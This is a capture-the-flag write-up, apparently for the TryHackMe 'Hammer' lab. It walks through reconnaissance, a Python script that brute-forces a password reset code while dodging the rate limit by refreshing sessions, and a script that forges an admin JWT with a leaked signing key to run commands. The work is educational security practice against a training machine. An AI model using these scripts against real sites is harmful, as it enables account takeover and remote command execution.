# TryHackMe Hammer

- **Source URL:** https://medium.com/@ziy4d0x/tryhackme-hammer-from-password-reset-bypass-to-rce-c5fac87aa31d?source=rss------bug_bounty-5
- **Fetched from:** https://medium.com/feed/@ziy4d0x
- **Fetched:** 2026-12-10
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/15009 (id 15009)
- **Method:** medium-rss-content readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
*Exploiting Password Reset Logic, Bypassing Rate Limits, and Abusing JWT Authentication*

### Introduction

In this write-up, I will walk through my approach to the [**Hammer**](https://tryhackme.com/room/hammer) room on [TryHackMe](https://tryhackme.com/). The challenge focuses on web application vulnerabilities, authentication bypass, and remote code execution.

During the process, we will discover an exposed log file, exploit a weak password reset mechanism, and abuse JWT authentication to escalate our privileges and execute commands on the target machine.

🎯 **Goal:** Exploit the web application, gain access to the user account, escalate privileges, and retrieve both flags.

### Stage 1: Reconnaissance

#### Nmap Scan

First, let’s start with an Nmap scan to identify the open ports and services running on the target.

nmap -sC -sV -p- -T4 \<TARGET-IP>

Since the web server is our likely entry point, let’s investigate it first.

#### Web Enumeration

Let’s add the target domain to our hosts file.

echo "\<TARGET-IP> hammer.thm" | sudo tee -a /etc/hosts

Now, visit:

http://hammer.thm:1337

We are redirected to a login page.

Next, let’s enumerate the available directories using Feroxbuster.

┌──(0xb0b㉿kali)-\[\~/Documents/tryhackme/hammer\]

└─$ feroxbuster -u 'http://hammer.thm:1337' -w /usr/share/wordlists/dirb/big.txt


\_\_\_ \_\_\_ \_\_ \_\_ \_\_ \_\_ \_\_ \_\_\_

|\_\_ |\_\_ |\_\_) |\_\_) | / \` / \ \\\_/ | | \ |\_\_

| |\_\_\_ | \ | \ | \\\_\_, \\\_\_/ / \ | |\_\_/ |\_\_\_

by Ben "epi" Risher 🤓 ver: 2.10.2

───────────────────────────┬──────────────────────

🎯 Target Url │ http://hammer.thm:1337

🚀 Threads │ 50

📖 Wordlist │ /usr/share/wordlists/dirb/big.txt

👌 Status Codes │ All Status Codes!

💥 Timeout (secs) │ 7

🦡 User-Agent │ feroxbuster/2.10.2

💉 Config File │ /etc/feroxbuster/ferox-config.toml

🔎 Extract Links │ true

🏁 HTTP methods │ \[GET\]

🔃 Recursion Depth │ 4

🎉 New Version Available │ https://github.com/epi052/feroxbuster/releases/latest

───────────────────────────┴──────────────────────

🏁 Press \[ENTER\] to use the Scan Management Menu™

──────────────────────────────────────────────────

404 GET 9l 31w 274c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter

403 GET 9l 28w 277c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter

200 GET 47l 111w 1664c http://hammer.thm:1337/reset\_password.php

200 GET 6l 2304w 232914c http://hammer.thm:1337/hmr\_css/bootstrap.min.css

200 GET 36l 83w 1326c http://hammer.thm:1337/

301 GET 9l 28w 320c http://hammer.thm:1337/javascript => http://hammer.thm:1337/javascript/

301 GET 9l 28w 320c http://hammer.thm:1337/phpmyadmin => http://hammer.thm:1337/phpmyadmin/

301 GET 9l 28w 316c http://hammer.thm:1337/vendor => http://hammer.thm:1337/vendor/

200 GET 0l 0w 0c http://hammer.thm:1337/vendor/autoload.php

200 GET 0l 0w 0c http://hammer.thm:1337/vendor/composer/ClassLoader.php

200 GET 0l 0w 0c http://hammer.thm:1337/vendor/composer/autoload\_real.php

200 GET 63l 136w 2071c http://hammer.thm:1337/vendor/composer/installed.json

200 GET 0l 0w 0c http://hammer.thm:1337/vendor/composer/autoload\_namespaces.php

200 GET 0l 0w 0c http://hammer.thm:1337/vendor/composer/autoload\_static.php

200 GET 0l 0w 0c http://hammer.thm:1337/vendor/composer/autoload\_psr4.php

200 GET 0l 0w 0c http://hammer.thm:1337/vendor/composer/autoload\_classmap.php

200 GET 19l 168w 1068c http://hammer.thm:1337/vendor/composer/LICENSE

200 GET 30l 224w 1529c http://hammer.thm:1337/vendor/firebase/php-jwt/LICENSE

200 GET 42l 100w 1173c http://hammer.thm:1337/vendor/firebase/php-jwt/composer.json

200 GET 170l 650w 8697c http://hammer.thm:1337/vendor/firebase/php-jwt/CHANGELOG.md

200 GET 424l 1529w 13516c http://hammer.thm:1337/vendor/firebase/php-jwt/README.md

301 GET 9l 28w 327c http://hammer.thm:1337/javascript/jquery => http://hammer.thm:1337/javascript/jquery/

301 GET 9l 28w 324c http://hammer.thm:1337/phpmyadmin/doc => http://hammer.thm:1337/phpmyadmin/doc/

200 GET 98l 278w 35231c http://hammer.thm:1337/phpmyadmin/favicon.icoWe also notice that the CSS directory uses an unusual naming convention.

By inspecting the page source, we notice that the application uses directory names starting with hmr\_.

This gives us an idea: instead of using the original wordlist, we can modify it by adding hmr\_ before every entry.

cp /usr/share/wordlists/dirb/big.txt .

sed 's/^/hmr\_/' big.txt > hmr\_big.txt

Now, run Feroxbuster again using the modified wordlist.

We now find a directory hmr\_logs, which has directory listing activated. This directory contains an error.logs file.

┌──(0xb0b㉿kali)-\[\~/Documents/tryhackme/hammer\]

└─$ feroxbuster -u 'http://hammer.thm:1337' -w hmr\_big.txt


\_\_\_ \_\_\_ \_\_ \_\_ \_\_ \_\_ \_\_ \_\_\_

|\_\_ |\_\_ |\_\_) |\_\_) | / \` / \ \\\_/ | | \ |\_\_

| |\_\_\_ | \ | \ | \\\_\_, \\\_\_/ / \ | |\_\_/ |\_\_\_

by Ben "epi" Risher 🤓 ver: 2.10.2

───────────────────────────┬──────────────────────

🎯 Target Url │ http://hammer.thm:1337

🚀 Threads │ 50

📖 Wordlist │ hmr\_big.txt

👌 Status Codes │ All Status Codes!

💥 Timeout (secs) │ 7

🦡 User-Agent │ feroxbuster/2.10.2

💉 Config File │ /etc/feroxbuster/ferox-config.toml

🔎 Extract Links │ true

🏁 HTTP methods │ \[GET\]

🔃 Recursion Depth │ 4

🎉 New Version Available │ https://github.com/epi052/feroxbuster/releases/latest

───────────────────────────┴──────────────────────

🏁 Press \[ENTER\] to use the Scan Management Menu™

──────────────────────────────────────────────────

403 GET 9l 28w 277c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter

404 GET 9l 31w 274c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter

200 GET 47l 111w 1664c http://hammer.thm:1337/reset\_password.php

200 GET 6l 2304w 232914c http://hammer.thm:1337/hmr\_css/bootstrap.min.css

200 GET 36l 83w 1326c http://hammer.thm:1337/

301 GET 9l 28w 317c http://hammer.thm:1337/hmr\_css => http://hammer.thm:1337/hmr\_css/

301 GET 9l 28w 320c http://hammer.thm:1337/hmr\_images => http://hammer.thm:1337/hmr\_images/

200 GET 1676l 9897w 792599c http://hammer.thm:1337/hmr\_images/hammer.webp

301 GET 9l 28w 316c http://hammer.thm:1337/hmr\_js => http://hammer.thm:1337/hmr\_js/

200 GET 2l 1294w 89501c http://hammer.thm:1337/hmr\_js/jquery-3.6.0.min.js

301 GET 9l 28w 318c http://hammer.thm:1337/hmr\_logs => http://hammer.thm:1337/hmr\_logs/

200 GET 9l 219w 1984c http://hammer.thm:1337/hmr\_logs/error.logs

\[####################\] - 25s 20480/20480 0s found:10 errors:0

\[####################\] - 24s 20469/20469 844/s http://hammer.thm:1337/

\[####################\] - 0s 20469/20469 193104/s http://hammer.thm:1337/hmr\_css/ => Directory listing

\[####################\] - 1s 20469/20469 34172/s http://hammer.thm:1337/hmr\_images/ => Directory listing

\[####################\] - 0s 20469/20469 84583/s http://hammer.thm:1337/hmr\_js/ => Directory listing

\[####################\] - 0s 20469/20469 208867/s http://hammer.thm:1337/hmr\_logs/ => Directory listing

Let’s inspect the log file.

┌──(0xb0b㉿kali)-\[\~/Documents/tryhackme/hammer\]

└─$ feroxbuster -u 'http://hammer.thm:1337' -w hmr\_big.txt


\_\_\_ \_\_\_ \_\_ \_\_ \_\_ \_\_ \_\_ \_\_\_

|\_\_ |\_\_ |\_\_) |\_\_) | / \` / \ \\\_/ | | \ |\_\_

| |\_\_\_ | \ | \ | \\\_\_, \\\_\_/ / \ | |\_\_/ |\_\_\_

by Ben "epi" Risher 🤓 ver: 2.10.2

───────────────────────────┬──────────────────────

🎯 Target Url │ http://hammer.thm:1337

🚀 Threads │ 50

📖 Wordlist │ hmr\_big.txt

👌 Status Codes │ All Status Codes!

💥 Timeout (secs) │ 7

🦡 User-Agent │ feroxbuster/2.10.2

💉 Config File │ /etc/feroxbuster/ferox-config.toml

🔎 Extract Links │ true

🏁 HTTP methods │ \[GET\]

🔃 Recursion Depth │ 4

🎉 New Version Available │ https://github.com/epi052/feroxbuster/releases/latest

───────────────────────────┴──────────────────────

🏁 Press \[ENTER\] to use the Scan Management Menu™

──────────────────────────────────────────────────

403 GET 9l 28w 277c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter

404 GET 9l 31w 274c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter

200 GET 47l 111w 1664c http://hammer.thm:1337/reset\_password.php

200 GET 6l 2304w 232914c http://hammer.thm:1337/hmr\_css/bootstrap.min.css

200 GET 36l 83w 1326c http://hammer.thm:1337/

301 GET 9l 28w 317c http://hammer.thm:1337/hmr\_css => http://hammer.thm:1337/hmr\_css/

301 GET 9l 28w 320c http://hammer.thm:1337/hmr\_images => http://hammer.thm:1337/hmr\_images/

200 GET 1676l 9897w 792599c http://hammer.thm:1337/hmr\_images/hammer.webp

301 GET 9l 28w 316c http://hammer.thm:1337/hmr\_js => http://hammer.thm:1337/hmr\_js/

200 GET 2l 1294w 89501c http://hammer.thm:1337/hmr\_js/jquery-3.6.0.min.js

301 GET 9l 28w 318c http://hammer.thm:1337/hmr\_logs => http://hammer.thm:1337/hmr\_logs/

200 GET 9l 219w 1984c http://hammer.thm:1337/hmr\_logs/error.logs

\[####################\] - 25s 20480/20480 0s found:10 errors:0

\[####################\] - 24s 20469/20469 844/s http://hammer.thm:1337/

\[####################\] - 0s 20469/20469 193104/s http://hammer.thm:1337/hmr\_css/ => Directory listing

\[####################\] - 1s 20469/20469 34172/s http://hammer.thm:1337/hmr\_images/ => Directory listing

\[####################\] - 0s 20469/20469 84583/s http://hammer.thm:1337/hmr\_js/ => Directory listing

\[####################\] - 0s 20469/20469 208867/s http://hammer.thm:1337/hmr\_logs/ => Directory listingThe log contains an authentication failure associated with:

The log contains an authentication failure associated with:

tester@hammer.thm

This gives us a valid email address to investigate the password reset functionality.

### Stage 2: Bypassing the Login

#### Analyzing the Login Page

The login page displays a generic error message when we enter incorrect credentials.

This means we cannot easily determine whether an email address exists by testing the normal login form.

However, there is another interesting feature: **Forgot Password**.

Let’s open:

http://hammer.thm:1337/reset\_password.php

When we submit an invalid email address, the application displays an error message.

This suggests that the password reset functionality may reveal whether an email address is registered.

Since we already found tester@hammer.thm in the log file, let's use it.

Analyzing the Password Reset Mechanism

When we request a password reset for the discovered email, the application asks us to enter a four-digit recovery code.

We also notice that the recovery process has a time limit of:

180 seconds

Let’s intercept the recovery request using Burp Suite.

Looking at the response headers, we discover an interesting value:

This value decreases with every submitted recovery code.

After eight attempts, the rate limit reaches zero.

At first, this seems to prevent brute-forcing the four-digit code.

However, we need to understand how the application handles sessions and rate limiting.

#### Understanding the Rate Limit

The recovery process uses a PHPSESSID cookie to identify the current session.

We might assume that creating a new session will reset the number of allowed attempts.

Let’s test this by requesting a new password reset without sending the previous session cookie.

The server creates a new PHPSESSID, and the response shows that we have eight attempts again.

This reveals an important weakness: **the application allows the recovery attempts to be refreshed by obtaining a new session during the recovery window.**

The recovery token itself remains valid during its 180-second lifetime, even when we create a new session.

#### Automating the Recovery Code Attempts

Since the recovery code contains four digits, there are 10,000 possible combinations:

0000 → 9999

We can automate the process using Python and curl.

The following script requests a password reset, retrieves the session cookie, and submits recovery codes. It obtains a fresh session periodically to restore the available attempts.

import subprocess

def get\_phpsessid():

reset\_command = \[

"curl", "-X", "POST",

"http://hammer.thm:1337/reset\_password.php",

"-d", "email=tester%40hammer.thm",

"-H", "Content-Type: application/x-www-form-urlencoded",

"-v"

\]

response = subprocess.run(

reset\_command,

capture\_output=True,

text=True

)

phpsessid = None

for line in response.stderr.splitlines():

if "Set-Cookie: PHPSESSID=" in line:

phpsessid = line.split("PHPSESSID=")\[1\].split(";")\[0\]

break

return phpsessid

def submit\_recovery\_code(phpsessid, recovery\_code):

recovery\_command = \[

"curl", "-X", "POST",

"http://hammer.thm:1337/reset\_password.php",

"-d", f"recovery\_code={recovery\_code}&s=180",

"-H", "Content-Type: application/x-www-form-urlencoded",

"-H", f"Cookie: PHPSESSID={phpsessid}",

"--silent"

\]

response = subprocess.run(

recovery\_command,

capture\_output=True,

text=True

)

return response.stdout

def main():

phpsessid = get\_phpsessid()

if not phpsessid:

print("Failed to retrieve initial PHPSESSID.")

return

for i in range(10000):

recovery\_code = f"{i:04d}"

if i % 7 == 0:

phpsessid = get\_phpsessid()

if not phpsessid:

print(f"Failed to retrieve PHPSESSID at attempt {i}.")

continue

response\_text = submit\_recovery\_code(

phpsessid,

recovery\_code

)

word\_count = len(response\_text.split())

if word\_count != 148:

print(f"Success! Recovery Code: {recovery\_code}")

print(f"PHPSESSID: {phpsessid}")

print(response\_text)

break

if \_\_name\_\_ == "\_\_main\_\_":

main()

The script uses the response word count to identify a response that differs from the normal unsuccessful response.

The value 148 comes from the observed response in this challenge. If the response changes, this detection condition may need adjustment.

#### Resetting the Password

All we have to do now is set the PHPSESSID in the browser and reload the page.

After we have reloaded the page, we can reset the password for the user tester@hammer.thm.

We choose a new password.

We then log in with the new credentials …

… and are forwarded to the dashboard. We see that we have the role user, can enter commands and are greeted with the first flag. After a short time, we are logged out.

We can retrieve the first flag from the dashboard.

### Stage 3: Analyzing the Command Execution Feature

First we look at what lets us log out, in the source we see a script that checks the cookies after an interval and if the condition is not met, we are logged out. If persistentSession is not set to True, we will be logged out. Using the OWASP ZAP tool, we can set this value permanently, but we can also continue our investigation using Burp Suite without being logged out.

Furthermore, there is a script that listens for a click event on the #submitCommand button and retrieves a command input by the user. It then sends an AJAX POST request to execute\_command.php, including the command and a JWT token in the request headers for authorization. Upon receiving a response, it displays the result or an error message in the #commandOutput element. This script is responsible for the command transmission.

#### Analysis Command Execution

We intercept the request to transfer the command using Burp Suite. We see the token in the header and in the cookie. Furthermore, we are not allowed to execute the ID command. We use FFuF with a word list to check which commands can be used.

Key File

It seems that we can only execute the ls command. Besides the pages and directories we already know there is a .key file present. We remember that our user role was displayed in the dashboard. It is possible that other roles can execute more.

#### JWT Token Creation

We analyze the JWT token using jwt.io and can make out the structure, in the header a kid is set, that points to a key file located at /var/www/mykey.key. Furthermore the token contains the role user. Maybe with another role like admin we would be able to execute arbitrary commands.

We recall the listing of our ls command, here we had a key file. The key file contains a hash value. Possibly the secret for signing a JWT token. So we can probably craft our own token, since we have access to the secret and can guess the location of the token for the kid.

Let’s create an admin token with a structure like this:

The first token we create is for the role user we already know, to confirm that our self-created token works. However, this is not shown below.

```
{
  "alg": "HS256",
  "kid": "/var/www/html/188ade1.key",
  "typ": "JWT"
}
{
  "iss": "http://hammer.thm",
  "aud": "http://hammer.thm",
  "iat": 1725193591,
  "exp": 1725199591,
  "data": {
    "user_id": 1,
    "email": "tester@hammer.thm",
    "role": "admin"
  }
}
HMACSHA256(
  base64UrlEncode(header) + "." +
  base64UrlEncode(payload),
  
)
```
We use a python script to create a token with admin role; we enter content line 4 and path of the secret line 10. We also set the expiry date a little higher for us.

import jwt

# The secret key from /var/www/mykey.key

secret\_key = "REDACTED"

# JWT header including 'kid'

header = {

"typ": "JWT",

"alg": "HS256",

"kid": "/var/www/html/REDACTED.key"

}

# Payload with the 'admin' role

payload = {

"iss": "http://hammer.thm",

"aud": "http://hammer.thm",

"iat": 1725193591,

"exp": 1725199591,

"data": {

"user\_id": 1,

"email": "tester@hammer.thm",

"role": "admin"

}

}

# Encode the JWT with the specific header

token = jwt.encode(payload, secret\_key, algorithm="HS256", headers=header)

# Print the generated token

print(token)

Running the script, we get a token, signed with the secret, located in the web root folder.

It is possible that the brute force takes longer than the 180 seconds that the token lasts. Therefore, the script may not necessarily find the valid token during its execution. Another attempt must then be made.

Using jwt.io, we are able to confirm its new content.

#### Arbitrary Remote Code Execution

Next, we replace the token value in the Authorization header and token cookie value. After that, we are able to execute arbitrary commands as admin. Using ID we see, we are www-data.

As www-data we are able to retrieve the second flag at /home/ubuntu.flag.txt.

At the end, I hope you enjoyed reading this write-up and found it useful and informative.
